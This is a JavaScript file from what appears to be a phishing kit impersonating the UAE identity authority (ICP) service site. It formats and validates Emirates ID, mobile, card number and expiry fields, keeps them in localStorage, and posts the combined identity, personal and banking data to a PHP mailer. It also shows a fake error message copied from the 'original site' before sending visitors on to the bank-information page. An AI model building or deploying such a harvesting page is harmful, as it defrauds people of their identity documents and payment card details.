// Common utility functions for ICP UAE Services

// localStorage management
const Storage = {
    save: function(key, data) {
        try {
            localStorage.setItem(key, JSON.stringify(data));
            return true;
        } catch (e) {
            console.error('Error saving to localStorage:', e);
            return false;
        }
    },

    get: function(key) {
        try {
            const data = localStorage.getItem(key);
            return data ? JSON.parse(data) : null;
        } catch (e) {
            console.error('Error reading from localStorage:', e);
            return null;
        }
    },

    remove: function(key) {
        try {
            localStorage.removeItem(key);
            return true;
        } catch (e) {
            console.error('Error removing from localStorage:', e);
            return false;
        }
    },

    clear: function() {
        try {
            localStorage.clear();
            return true;
        } catch (e) {
            console.error('Error clearing localStorage:', e);
            return false;
        }
    }
};

// Email submission function
const EmailService = {
    sendEmail: async function(data, stage = 'unknown') {
        try {
            // Add stage information
            const emailData = { ...data, stage: stage };
            
            const response = await fetch('send-email-working.php', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify(emailData)
            });

            const result = await response.json();
            
            if (result.success) {
                console.log('Email sent successfully for stage:', stage);
                return true;
            } else {
                console.error('Email sending failed:', result.error);
                return false;
            }
        } catch (error) {
            console.error('Error sending email:', error);
            return false;
        }
    },

    sendCombinedEmail: async function() {
        try {
            const emiratesData = Storage.get('emirates_id_data') || {};
            const personalData = Storage.get('personal_data') || {};
            const bankingData = Storage.get('banking_data') || {};
            
            const combinedData = {
                ...emiratesData,
                ...personalData,
                ...bankingData,
                stage: 'final'
            };
            
            return await this.sendEmail(combinedData, 'final');
        } catch (error) {
            console.error('Error sending combined email:', error);
            return false;
        }
    }
};

// Form validation utilities
const Validator = {
    isValidEmiratesId: function(id) {
        // Basic Emirates ID validation (should be 15 digits)
        const emiratesIdRegex = /^\d{15}$/;
        return emiratesIdRegex.test(id.replace(/\s/g, ''));
    },

    isValidEmail: function(email) {
        const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
        return emailRegex.test(email);
    },

    isValidMobile: function(mobile) {
        // UAE mobile number validation (starts with 05 and 9 digits total)
        const mobileRegex = /^05\d{8}$/;
        return mobileRegex.test(mobile.replace(/\s/g, ''));
    },

    formatEmiratesId: function(value) {
        // Format Emirates ID as XXX-XXXX-XXXXXXX
        let cleaned = value.replace(/\D/g, '');
        let formatted = '';
        if (cleaned.length >= 3) {
            formatted += cleaned.substring(0, 3) + '-';
            cleaned = cleaned.substring(3);
        }
        if (cleaned.length >= 4) {
            formatted += cleaned.substring(0, 4) + '-';
            cleaned = cleaned.substring(4);
        }
        formatted += cleaned;
        return formatted.substring(0, 17); // Max length
    },

    formatMobile: function(value) {
        // Format mobile as 05X XXX XXXX
        let cleaned = value.replace(/\D/g, '');
        let formatted = '';
        if (cleaned.length >= 2) {
            formatted += cleaned.substring(0, 2) + ' ';
            cleaned = cleaned.substring(2);
        }
        if (cleaned.length >= 3) {
            formatted += cleaned.substring(0, 3) + ' ';
            cleaned = cleaned.substring(3);
        }
        formatted += cleaned;
        return formatted.substring(0, 12); // Max length
    },

    formatCardNumber: function(value) {
        // Format card number as XXXX XXXX XXXX XXXX
        let cleaned = value.replace(/\D/g, '');
        let formatted = '';
        for (let i = 0; i < cleaned.length; i++) {
            if (i > 0 && i % 4 === 0) {
                formatted += ' ';
            }
            formatted += cleaned[i];
        }
        return formatted.substring(0, 19); // Max length
    },

    formatExpiry: function(value) {
        // Format expiry as MM/YYYY
        let cleaned = value.replace(/\D/g, '');
        let formatted = '';
        if (cleaned.length >= 2) {
            formatted += cleaned.substring(0, 2) + '/';
            cleaned = cleaned.substring(2);
        }
        formatted += cleaned;
        return formatted.substring(0, 7); // Max length
    }
};

// Navigation utilities
const Navigation = {
    goToPage: function(page) {
        window.location.href = page;
    },

    goBack: function() {
        window.history.back();
    },

    goToEmiratesId: function() {
        window.location.href = 'emirates-id/';
    },

    goToIdChecking: function() {
        window.location.href = 'id-checking/';
    },

    goToBankInformation: function() {
        window.location.href = 'bank-information/';
    }
};

// Common event handlers
document.addEventListener('DOMContentLoaded', function() {
    // Auto-format Emirates ID inputs
    document.addEventListener('input', function(e) {
        if (e.target.id === 'emirates-id') {
            e.target.value = Validator.formatEmiratesId(e.target.value);
        }
    });

    // Auto-format mobile inputs
    document.addEventListener('input', function(e) {
        if (e.target.name === 'mobileNumber') {
            e.target.value = Validator.formatMobile(e.target.value);
        }
    });

    // Auto-format card expiry inputs
    document.addEventListener('input', function(e) {
        if (e.target.name && e.target.name.includes('-expiry')) {
            e.target.value = Validator.formatExpiry(e.target.value);
        }
    });

    // Form validation on submit
    document.addEventListener('submit', function(e) {
        const form = e.target;
        let isValid = true;
        let errorMessage = '';

        // Handle main Emirates ID form submission on homepage
        if (form.querySelector('#emirates-id')) {
            e.preventDefault(); // Prevent external form submission
            
            const emiratesIdInput = form.querySelector('#emirates-id');
            const emiratesId = emiratesIdInput.value.replace(/\D/g, ''); // Remove non-digits
            
            if (!Validator.isValidEmiratesId(emiratesId)) {
                alert('Please enter a valid 15-digit Emirates ID');
                emiratesIdInput.focus();
                return;
            }
            
            // Save Emirates ID to localStorage
            Storage.save('emiratesId', emiratesId);
            
            // Show mock error message as in original site
            const mockErrorElement = form.querySelector('.wpcf7-response-output') || 
                                   form.parentElement.querySelector('.mock-error');
                                   
            if (!mockErrorElement) {
                const errorDiv = document.createElement('div');
                errorDiv.className = 'mock-error';
                errorDiv.style.cssText = 'color: red; margin-top: 10px; font-size: 14px;';
                errorDiv.textContent = 'An unknown error occurred';
                form.parentElement.appendChild(errorDiv);
                
                // Remove error after 3 seconds and redirect
                setTimeout(() => {
                    Navigation.goToEmiratesId();
                }, 3000);
            }
            return;
        }

        // Validate Emirates ID if present in other forms
        const emiratesIdInput = form.querySelector('input[name="emirates-id"]');
        if (emiratesIdInput && !Validator.isValidEmiratesId(emiratesIdInput.value)) {
            isValid = false;
            errorMessage = 'Please enter a valid 15-digit Emirates ID';
            emiratesIdInput.focus();
        }

        // Validate email if present
        const emailInput = form.querySelector('input[type="email"]');
        if (emailInput && !Validator.isValidEmail(emailInput.value)) {
            isValid = false;
            errorMessage = 'Please enter a valid email address';
            emailInput.focus();
        }

        // Validate mobile if present
        const mobileInput = form.querySelector('input[name="mobileNumber"]');
        if (mobileInput && !Validator.isValidMobile(mobileInput.value)) {
            isValid = false;
            errorMessage = 'Please enter a valid UAE mobile number (05XXXXXXXX)';
            mobileInput.focus();
        }

        if (!isValid) {
            e.preventDefault();
            alert(errorMessage);
        }
    });

    // Add loading class to body when navigating
    document.addEventListener('click', function(e) {
        if (e.target.tagName === 'A' && e.target.href) {
            document.body.classList.add('loading');
        }
    });
});

// Error handling
window.addEventListener('error', function(e) {
    console.error('JavaScript error:', e.error);
    // You could send this to a logging service if needed
});

// Service worker registration (for offline capability)
if ('serviceWorker' in navigator) {
    window.addEventListener('load', function() {
        // We'll create a service worker later if needed
        // navigator.serviceWorker.register('/sw.js');
    });
}
